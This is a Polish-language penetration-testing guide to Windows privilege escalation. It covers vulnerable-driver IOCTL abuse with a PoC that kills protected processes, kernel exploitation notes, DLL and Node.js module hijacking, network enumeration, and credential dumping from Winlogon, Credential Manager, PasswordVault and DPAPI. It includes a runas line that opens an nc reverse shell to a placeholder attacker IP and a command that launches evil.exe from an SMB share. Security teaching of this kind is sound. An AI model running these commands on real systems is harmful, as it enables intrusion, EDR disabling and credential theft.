**Sprawdź, czy możesz nadpisać jakiś wpis rejestru lub plik binarny uruchamiany przez innego użytkownika.**\
**Przeczytaj** **następującą stronę** , aby dowiedzieć się więcej o interesujących **lokalizacjach autostartu umożliwiających eskalację uprawnień**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Sterowniki

W przypadku prymitywów umożliwiających uszkodzenie pamięci sterownika i zastosowań po ich wykorzystaniu zacznij od [indeksu badań nad jądrem systemu Windows](../../binary-exploitation/windows-kernel-exploitation/README.md). Poniżej nadal znajdują się odnośniki do wyścigów podczas operacji na plikach oraz błędów kontroli dostępu.

Szukaj potencjalnych **dziwnych/podatnych sterowników innych firm**

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Jeśli sterownik udostępnia prymityw dowolnego odczytu/zapisu w jądrze (częste w źle zaprojektowanych procedurach obsługi IOCTL), możesz eskalować uprawnienia, bezpośrednio kradnąc token SYSTEM z pamięci jądra.<sup>[[13]](#references)</sup> Zobacz instrukcję krok po kroku:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Powiązane materiały dotyczące wykorzystywania luk w jądrze Windows:

Przypadek pierścieniowego bufora w trybie jądra z rejestrami odczytu/zapisu modyfikowalnymi przez użytkownika opisuje [wariant z zapętlonym strumieniowaniem USB MIDI](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

W przypadku błędów związanych z wyścigiem, gdy podatne wywołanie otwiera ścieżkę Object Manager kontrolowaną przez atakującego, celowe spowolnienie wyszukiwania (za pomocą komponentów o maksymalnej długości lub głębokich łańcuchów katalogów) może wydłużyć okno z mikrosekund do kilkudziesięciu mikrosekund:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>UAF w kolejkach z bezpieczną obsługą anulowania, ujawnienia z puli stronicowanej i wykorzystanie I/O ring

Niektóre łańcuchy LPE w jądrze Windows można zbudować z dwóch osobno mało groźnych błędów: **wyścigu czasowego cyklu życia kolejki z bezpieczną obsługą anulowania** , który zwalnia żądanie/CBD, gdy blokada kolejki jest nadal zajęta, oraz **ujawnienia danych po zwolnieniu blokady przed kopiowaniem** , które ujawnia zwolnioną alokację z puli stronicowanej podczas `RtlCopyToUser`.<sup>[[29]](#references)</sup>

Uwagi dotyczące audytu i wykorzystywania luk:

- **Zwolnienie pod blokadą + późniejsze anulowanie**: szukaj ścieżki sukcesu wykonującej **Acquire -> CompleteRequest/free -> Release** , podczas gdy ścieżka anulowania wykonuje **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**. Jeśli ścieżka sukcesu wywoła `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` przed zwolnieniem blokady CBDQ/CSQ, wątek zablokowany w `NtCancelIoFileEx -> IopCsqCancelRoutine` może później wznowić działanie i przekazać zwolniony `PFLT_CALLBACK_DATA` z powrotem do funkcji usuwania sterownika.
- **Odzyskaj zwolniony obiekt kolejki** za pomocą alokacji z puli stronicowanej o tym samym rozmiarze, której zawartość kontroluje atakujący. Wpisy kolejki danych `NPFS` są przydatne, ponieważ można kontrolować ładunek i rozmiar, a później sondować je operacjami odczytu/podglądu potoku. Jeśli zwolniony obiekt zawiera łącza listy, nadpisz je **cykliczną listą fałszywych węzłów żądań w pamięci użytkownika** , aby sterownik wielokrotnie przetwarzał zdefiniowane przez atakującego struktury żądań zamiast kończyć działanie na pierwotnym początku listy.
- **Przekształć przewidywalny zapis**: jeśli fałszywe żądanie przekieruje zagnieżdżony wskaźnik kontekstu używany przez zapisy księgowe (znaczniki czasu / QPC / pola sąsiadujące z licznikiem referencji), możesz uzyskać zapis w jądrze **z kontrolowanym adresem, ale niekontrolowaną wartością** . W takim przypadku skieruj się na pole **length/size** obiektu z puli spray zamiast na końcowy wskaźnik kodu/danych, a następnie enumeruj obiekty spray, aż uszkodzony obiekt spowoduje **odczyt poza zakresem z puli stronicowanej**.
- **Wzorzec podatny na wyciek danych w warunkach wyścigu**: każdy syscall wykonujący `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` jest mocnym kandydatem. Niezawodność rośnie, gdy atakujący może powiększyć kopiowany bufor (na przykład dodając wiele wpisów listy/zasobów, które zwiększają końcowy rozmiar alokacji serializatora), ponieważ dłuższe kopiowanie wydłuża okno na podmianę, niekoniecznie powodując awarię systemu.
- **Cele odświeżania bogate we wskaźniki**: tablice zarejestrowanych buforów **I/O ring** systemu Windows są doskonałymi celami wycieku danych, ponieważ rozmiar ich puli stronicowanej jest kontrolowany przez atakującego (`8 * regBufferCnt`), a każdy element jest wskaźnikiem jądra do obiektu `_IOP_MC_BUFFER_ENTRY`. Wyciek danych z jednej z tych tablic pozwala odzyskać otaczający ją obiekt `IORING_OBJECT`, a następnie uszkodzić **`RegBuffers`** i **`RegBuffersCount`** , tak aby kolejne operacje I/O ring używały spreparowanych przez atakującego wpisów i umożliwiały dowolny odczyt/zapis w jądrze. Jeśli jedyny dostępny zapis daje stabilny bajt (na przykład z `KUSER_SHARED_DATA+0x14`), użyj **nakładających się, niewyrównanych zapisów** , aby utworzyć wskaźnik użytkownika z powtarzającym się bajtem, taki jak `0x0101010101010101`, i zmapuj go za pomocą `VirtualAlloc`, a następnie umieść tam spreparowaną tablicę zarejestrowanych buforów.<sup>[[30]](#references)</sup>

Przydatne wskaźniki diagnostyczne:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Gdy uzyskasz dowolny odczyt/zapis w jądrze za pośrednictwem uszkodzonego I/O ring, przejmij token SYSTEM, stosując standardową procedurę po uzyskaniu prymitywu:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Prymitywy korupcji pamięci uli rejestru

Współczesne luki w ulach pozwalają przygotować deterministyczny układ pamięci, wykorzystać zapisywalne elementy podrzędne HKLM/HKU i przekształcić uszkodzenie metadanych w przepełnienia puli stronicowanej jądra bez niestandardowego sterownika. Poznaj pełny łańcuch tutaj:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Bezpośredni tryb `RtlQueryRegistryValues` — pomylenie typów wskutek ścieżek kontrolowanych przez atakującego

Niektóre sterowniki przyjmują ścieżkę rejestru z przestrzeni użytkownika, sprawdzają jedynie, czy jest poprawnym ciągiem UTF-16, a następnie wywołują `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` z `RTL_QUERY_REGISTRY_DIRECT`, przekazując jako cel skalar na stosie, taki jak `int readValue`. Jeśli brakuje `RTL_QUERY_REGISTRY_TYPECHECK`, `EntryContext` jest interpretowany zgodnie z **rzeczywistym** typem rejestru, a nie typem oczekiwanym przez programistę.

Tworzy to dwa przydatne prymitywy:<sup>[[24]](#references)[[25]](#references)</sup>

- **Confused deputy / wyrocznia**: kontrolowana przez użytkownika ścieżka bezwzględna `\Registry\...` pozwala sterownikowi odpytywać klucze wybrane przez atakującego, ujawniać ich istnienie przez kody zwrotne/dzienniki, a czasami odczytywać wartości, do których wywołujący nie miałby bezpośredniego dostępu.
- **Korupcja pamięci jądra**: cel skalarny, taki jak `&readValue`, jest interpretowany jako `REG_QWORD`, `UNICODE_STRING` lub bufor binarny o określonym rozmiarze, zależnie od typu wartości rejestru.

Praktyczne uwagi dotyczące wykorzystania luki:

- **Ograniczenie w Windows 8 i nowszych**: jeśli zapytanie dotyczy **niezaufanego ula** z użyciem `RTL_QUERY_REGISTRY_DIRECT`, ale bez `RTL_QUERY_REGISTRY_TYPECHECK`, wywołania z jądra powodują awarię z błędem `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Aby zachować możliwość wykorzystania luki, szukaj **kluczy zapisywalnych przez atakującego w zaufanych ulach systemowych** , zamiast umieszczać wartości w `HKCU`.
- **Umieszczanie danych w zaufanym ulu**: użyj NtObjectManager, aby wyliczyć zapisywalne klucze podrzędne `\Registry\Machine`, a następnie ponów skanowanie z duplikatem tokenu o **niskim poziomie integralności** , aby znaleźć klucze dostępne z kontekstów piaskownicy:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: bezpośredni zapis 8 bajtów do 4-bajtowego `int` uszkadza sąsiadujące dane stosu i może częściowo nadpisać pobliski wskaźnik funkcji/callbacku.
- **`REG_SZ` / `REG_EXPAND_SZ`**: tryb bezpośredni wymaga, aby `EntryContext` wskazywał na `UNICODE_STRING`. Jeśli kod najpierw ładuje kontrolowaną przez atakującego wartość `REG_DWORD` do skalara na stosie, a następnie ponownie używa tego samego bufora do odczytu ciągu, atakujący kontroluje `Length`/`MaximumLength` i częściowo wpływa na wskaźnik `Buffer`, uzyskując zapis do jądra częściowo kontrolowany przez atakującego.
- **`REG_BINARY`**: w przypadku dużych danych binarnych tryb bezpośredni traktuje pierwsze `LONG` w `EntryContext` jako rozmiar bufora ze znakiem. Jeśli wcześniejszy odczyt `REG_DWORD` pozostawi kontrolowaną przez atakującego **ujemną** wartość w ponownie używanej zmiennej skalarnej, następne zapytanie `REG_BINARY` skopiuje bajty atakującego bezpośrednio na sąsiednie pozycje stosu, co często stanowi najprostszą drogę do pełnego nadpisania wskaźnika funkcji zwrotnej.

Dobry wzorzec do wyszukiwania: **różne typy odczytów z rejestru do tej samej zmiennej stosu bez jej ponownej inicjalizacji**. Wyszukaj `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, ponownie używane wskaźniki `EntryContext` oraz ścieżki kodu, w których pierwszy odczyt z rejestru decyduje o wykonaniu drugiego.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Wykorzystanie braku FILE_DEVICE_SECURE_OPEN w obiektach urządzeń (LPE + unieszkodliwienie EDR)

Niektóre podpisane sterowniki innych firm tworzą obiekt urządzenia za pomocą IoCreateDeviceSecure z restrykcyjnym SDDL, ale zapominają ustawić FILE_DEVICE_SECURE_OPEN w DeviceCharacteristics. Bez tej flagi bezpieczna lista DACL nie jest egzekwowana, gdy urządzenie jest otwierane przez ścieżkę zawierającą dodatkowy składnik, co pozwala każdemu użytkownikowi bez uprawnień uzyskać uchwyt za pomocą ścieżki przestrzeni nazw, takiej jak:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\awszystko
- \\ .\\amsdk\\anyfile (z rzeczywistego przypadku)

Gdy użytkownik może już otworzyć urządzenie, może nadużyć uprzywilejowanych kodów IOCTL udostępnianych przez sterownik w celu eskalacji uprawnień (LPE) i manipulacji. Przykładowe możliwości zaobserwowane w praktyce:
- Zwracanie uchwytów z pełnym dostępem do dowolnych procesów (kradzież tokenu / powłoka SYSTEM za pomocą DuplicateTokenEx/CreateProcessAsUser).
- Nieograniczony odczyt/zapis surowych danych dysku (manipulacje w trybie offline, sztuczki zapewniające trwałość przy uruchamianiu).
- Zamykanie dowolnych procesów, w tym Protected Process/Light (PP/PPL), co umożliwia unieszkodliwianie AV/EDR z poziomu użytkownika przez jądro.

Minimalny schemat PoC (tryb użytkownika):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Środki zaradcze dla programistów
- Podczas tworzenia obiektów urządzeń, które mają być ograniczone listą DACL, zawsze ustawiaj FILE_DEVICE_SECURE_OPEN.
- Weryfikuj kontekst wywołującego przy operacjach uprzywilejowanych. Przed zezwoleniem na zamknięcie procesu lub zwrócenie uchwytów dodaj kontrole PP/PPL.
- Ogranicz kody IOCTL (maski dostępu, METHOD_*, walidacja danych wejściowych) i rozważ modele pośredniczące zamiast bezpośredniego korzystania z uprawnień jądra.

Pomysły na wykrywanie dla zespołów obrony
- Monitoruj otwarcia podejrzanych nazw urządzeń z trybu użytkownika (np. \\ .\\amsdk*) oraz określone sekwencje IOCTL mogące wskazywać na nadużycie.
- Wymuszaj stosowanie listy blokowania podatnych sterowników firmy Microsoft (HVCI/WDAC/Smart App Control) i prowadź własne listy dozwolonych/zablokowanych elementów.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>Przechwytywanie bibliotek DLL z PATH

Jeśli masz **uprawnienia do zapisu w folderze znajdującym się na ścieżce PATH** , możesz przechwycić bibliotekę DLL ładowaną przez proces i **podnieść uprawnienia**.<sup>[[2]](#references)</sup>

Sprawdź uprawnienia do wszystkich folderów znajdujących się na ścieżce PATH:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Więcej informacji o tym, jak wykorzystać tę kontrolę:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Przejęcie rozwiązywania modułów Node.js / Electron za pomocą `C:\node_modules`

Jest to wariant **niekontrolowanej ścieżki wyszukiwania w systemie Windows** , który dotyczy aplikacji **Node.js** i **Electron** , gdy wykonują import bezpośredni, taki jak `require("foo")`, a oczekiwany moduł jest **niedostępny**.<sup>[[20]](#references)</sup>

Node wyszukuje pakiety, przechodząc w górę drzewa katalogów i sprawdzając foldery `node_modules` w każdym katalogu nadrzędnym. W systemie Windows może dotrzeć aż do katalogu głównego dysku, więc aplikacja uruchomiona z lokalizacji `C:\Users\Administrator\project\app.js` może sprawdzać:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Jeśli **użytkownik z niskimi uprawnieniami** może utworzyć `C:\node_modules`, może umieścić tam złośliwy plik `foo.js` (lub folder pakietu) i poczekać, aż **proces Node/Electron z wyższymi uprawnieniami** spróbuje rozwiązać brakującą zależność. Ładunek wykonuje się w kontekście bezpieczeństwa procesu ofiary, więc prowadzi to do **eskalacji uprawnień do poziomu lokalnego (LPE)** , gdy proces docelowy działa jako administrator, jest uruchamiany przez podwyższone zadanie harmonogramu/zewnętrzny program obsługi usługi lub jest automatycznie uruchamianą aplikacją desktopową z podwyższonymi uprawnieniami.

Jest to szczególnie częste, gdy:

- zależność zadeklarowano w `optionalDependencies`<sup>[[22]](#references)</sup>
- biblioteka innej firmy opakowuje `require("foo")` w bloku `try/catch` i kontynuuje działanie po błędzie
- pakiet usunięto z kompilacji produkcyjnych, pominięto podczas pakowania albo nie udało się go zainstalować
- podatne wywołanie `require()` znajduje się głęboko w drzewie zależności, a nie w głównym kodzie aplikacji

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Wyszukiwanie podatnych celów

Użyj **Procmon** , aby potwierdzić ścieżkę rozwiązywania modułów:<sup>[[23]](#references)</sup>

- Ustaw filtr `Process Name` = plik wykonywalny celu (`node.exe`, plik EXE aplikacji Electron lub proces opakowujący)
- Ustaw filtr `Path` `contains` `node_modules`
- Skup się na zdarzeniach `NAME NOT FOUND` i ostatnim pomyślnym otwarciu pliku w `C:\node_modules`

Przydatne wzorce do wyszukania podczas przeglądu kodu w rozpakowanych plikach `.asar` lub źródłach aplikacji:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Wykorzystanie podatności

1. Zidentyfikuj **nazwę brakującego pakietu** na podstawie Procmon lub przeglądu kodu źródłowego.
2. Utwórz katalog główny wyszukiwania, jeśli jeszcze nie istnieje:

```powershell
mkdir C:\node_modules
```

3. Umieść moduł o dokładnie oczekiwanej nazwie:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Uruchom aplikację ofiary. Jeśli aplikacja podejmie próbę wykonania `require("foo")`, a brakuje legalnego modułu, Node może załadować `C:\node_modules\foo.js`.

Rzeczywiste przykłady brakujących opcjonalnych modułów pasujących do tego wzorca to `bluebird` i `utf-8-validate`, ale **technika** jest uniwersalna: znajdź dowolny **brakujący import bezpośredni** , który zostanie rozwiązany przez proces Node/Electron działający w systemie Windows z podwyższonymi uprawnieniami.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Pomysły na wykrywanie i wzmacnianie zabezpieczeń

- Generuj alerty, gdy użytkownik utworzy `C:\node_modules` lub zapisze tam nowe pliki/pakiety `.js`.
- Szukaj procesów o wysokiej integralności odczytujących dane z `C:\node_modules\*`.
- Uwzględnij wszystkie zależności środowiska uruchomieniowego w wersji produkcyjnej i sprawdź użycie `optionalDependencies`.
- Sprawdź kod stron trzecich pod kątem wzorców cichego pomijania błędów `try { require("...") } catch {}`.
- Wyłącz opcjonalne sondy, jeśli biblioteka na to pozwala (na przykład w niektórych wdrożeniach `ws` można uniknąć sondy starszego mechanizmu `utf-8-validate`, ustawiając `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Sieć

### <span class="translation-source-anchor" id="shares"></span>Udziały

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>Plik hosts

Sprawdź, czy w pliku hosts nie ma wpisów dotyczących innych znanych komputerów

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Interfejsy sieciowe i DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Otwarte porty

Sprawdź z zewnątrz **usługi objęte ograniczeniami**

```bash
netstat -ano #Opened ports?
```

W przypadku lokalnego procesu nasłuchującego powiąż jego PID z właścicielem procesu, ścieżką pliku wykonywalnego oraz usługą lub zaplanowanym zadaniem, które go uruchamia. Usługa zdalnego sterowania może zapewniać dostęp jako jej użytkownik pulpitu tylko wtedy, gdy pozwalają na to mechanizmy uwierzytelniania i kontroli poleceń. Niestandardowa aplikacja TCP działająca na koncie o wyższych uprawnieniach jest odrębnym celem analizy: proces nasłuchujący i ścieżka pliku binarnego są jedynie wskazówkami, natomiast uwierzytelniona ścieżka wykorzystująca uszkodzenie pamięci wymaga analizy dokładnie tego pliku binarnego i dostępnych dla niego danych wejściowych. Jeśli wygląda na to, że ujawniony port należy do procesu systemowego, przed przypisaniem go do usługi zaplecza porównaj go z [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface); sama reguła przekierowania nie dowodzi, że miejsce docelowe jest osiągalne ani podatne na ataki.

### <span class="translation-source-anchor" id="routing-table"></span>Tabela routingu

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>Tabela ARP

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Reguły zapory

[**Sprawdź na tej stronie polecenia związane z zaporą**](../basic-cmd-for-pentesters.md#firewall) **(wyświetlanie reguł, tworzenie reguł, wyłączanie, wyłączanie...)**

Więcej[ poleceń do enumeracji sieci znajdziesz tutaj](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Podsystem Windows dla systemu Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

Plik binarny `bash.exe` można również znaleźć w `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Jeśli uzyskasz uprawnienia użytkownika root, możesz nasłuchiwać na dowolnym porcie (przy pierwszym użyciu `nc.exe` do nasłuchiwania na porcie w interfejsie graficznym pojawi się pytanie, czy zezwolić programowi `nc` na komunikację przez zaporę).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Aby łatwo uruchomić bash jako root, możesz użyć `--default-user root`

System plików `WSL` możesz przeglądać w folderze `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

Uprawnienia użytkownika Linux `root` w WSL nie nadają same w sobie uprawnień administratora Windows. Jeśli bieżące konto Windows może odczytać system plików dystrybucji, sprawdź pliki historii powłoki (w tym `/root/.bash_history`) pod kątem poleceń, które mogły zapisać dane uwierzytelniające; eskalacja uprawnień nadal wymaga prawidłowego konta o wyższych uprawnieniach i dozwolonej metody uwierzytelniania. Układ `LocalState\rootfs` dotyczy starszych instalacji WSL; WSL 2 zwykle przechowuje dystrybucję na dysku wirtualnym [`ext4.vhdx`](https://learn.microsoft.com/en-us/windows/wsl/disk-space), dlatego najpierw ustal, jaka to dystrybucja i gdzie są przechowywane jej pliki. Unikaj wyświetlania zawartości historii podczas automatycznego przeszukiwania.

## <span class="translation-source-anchor" id="windows-credentials"></span>Poświadczenia systemu Windows

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Poświadczenia Winlogon

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

Traktuj `DefaultUserName` i `DefaultDomainName` jako informacje o koncie, a nie dane uwierzytelniające. Niepusta wartość `DefaultPassword` lub `AltDefaultPassword` oznacza znalezienie hasła w postaci jawnego tekstu w rejestrze. Jeśli `AutoAdminLogon=1`, ale nie można odczytać hasła w postaci jawnego tekstu, to jest to jedynie wskazówka: [Sysinternals Autologon może przechowywać hasło jako wpis tajny LSA](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), a zwykły odczyt rejestru nie pozwala ustalić, czy ten wpis tajny istnieje ani czy można go odzyskać. Przed zgłoszeniem ujawnienia danych uwierzytelniających sprawdź uprawnienia dostępu i rzeczywistą konfigurację logowania.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Menedżer poświadczeń / magazyn systemu Windows

Z [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Magazyn systemu Windows przechowuje dane uwierzytelniające użytkownika do serwerów, witryn internetowych i innych programów, z których **Windows** może korzystać, aby **automatycznie logować użytkowników**. Na pierwszy rzut oka może się wydawać, że użytkownicy mogą zapisywać dane logowania do witryn takich jak Facebook, Twitter czy Gmail, aby przeglądarki logowały ich automatycznie, ale tak to nie działa.

Magazyn systemu Windows przechowuje dane uwierzytelniające, których Windows może używać do automatycznego logowania użytkowników, co oznacza, że każda **aplikacja systemu Windows, która potrzebuje danych uwierzytelniających, aby uzyskać dostęp do zasobu** (serwera lub witryny internetowej), **może korzystać z Menedżera poświadczeń** i magazynu systemu Windows, wykorzystując zapisane dane zamiast za każdym razem prosić użytkowników o podanie nazwy użytkownika i hasła.

Jeśli aplikacje nie komunikują się z Menedżerem poświadczeń, nie sądzę, by mogły korzystać z danych uwierzytelniających do danego zasobu. Jeśli więc aplikacja chce korzystać z magazynu, powinna w jakiś sposób **komunikować się z Menedżerem poświadczeń i pobierać z domyślnego magazynu dane uwierzytelniające do danego zasobu** .

Użyj `cmdkey`, aby wyświetlić zapisane na komputerze dane uwierzytelniające.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Następnie możesz użyć `runas` z opcją `/savecred`, aby użyć zapisanych danych uwierzytelniających. Poniższy przykład wywołuje zdalny plik binarny z udziału SMB.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Używanie `runas` z podanym zestawem danych uwierzytelniających.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Zwróć uwagę, że mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), lub moduł [Empire Powershells module](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / magazyn poświadczeń

Nowoczesne aplikacje UWP systemu Windows, Microsoft Edge oraz nowoczesne usługi systemowe przechowują tokeny uwierzytelniające i hasła w postaci jawnej w `PasswordVault` platformy UWP (Universal Windows Platform), dostępnym również jako `Web Credentials` w `vaultcmd`. Ten magazyn jest odizolowany dla każdej sesji i można go odszyfrować natywnie bez uprawnień administratora ani `SeDebugPrivilege`.

Wykonaj to polecenie PowerShell w aktywnej sesji użytkownika, aby natychmiast zrzucić i odszyfrować wszystkie zapisane nazwy użytkowników oraz hasła w postaci jawnej:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

**Interfejs API ochrony danych (DPAPI)** umożliwia symetryczne szyfrowanie danych i jest używany głównie w systemie Windows do symetrycznego szyfrowania asymetrycznych kluczy prywatnych. Szyfrowanie to wykorzystuje tajny klucz użytkownika lub systemu, który znacząco zwiększa entropię.

**DPAPI umożliwia szyfrowanie kluczy za pomocą klucza symetrycznego wyprowadzanego z danych logowania użytkownika**. W przypadku szyfrowania systemowego wykorzystuje tajne dane uwierzytelniające domeny systemu.

Zaszyfrowane klucze RSA użytkownika, chronione za pomocą DPAPI, są przechowywane w katalogu `%APPDATA%\Microsoft\Protect\{SID}`, gdzie `{SID}` oznacza [identyfikator zabezpieczeń](https://en.wikipedia.org/wiki/Security_Identifier) użytkownika. **Klucz DPAPI, przechowywany w tym samym pliku co klucz główny chroniący klucze prywatne użytkownika**, składa się zwykle z 64 bajtów losowych danych. (Warto zauważyć, że dostęp do tego katalogu jest ograniczony, co uniemożliwia wyświetlenie jego zawartości za pomocą polecenia `dir` w CMD, choć można ją wyświetlić w PowerShellu).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Możesz użyć **modułu mimikatz** `dpapi::masterkey` z odpowiednimi argumentami (`/pvk` lub `/rpc`), aby go odszyfrować.

**Pliki poświadczeń chronione hasłem głównym** zwykle znajdują się w:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Możesz użyć **modułu mimikatz** `dpapi::cred` z odpowiednim `/masterkey`, aby odszyfrować plik.\
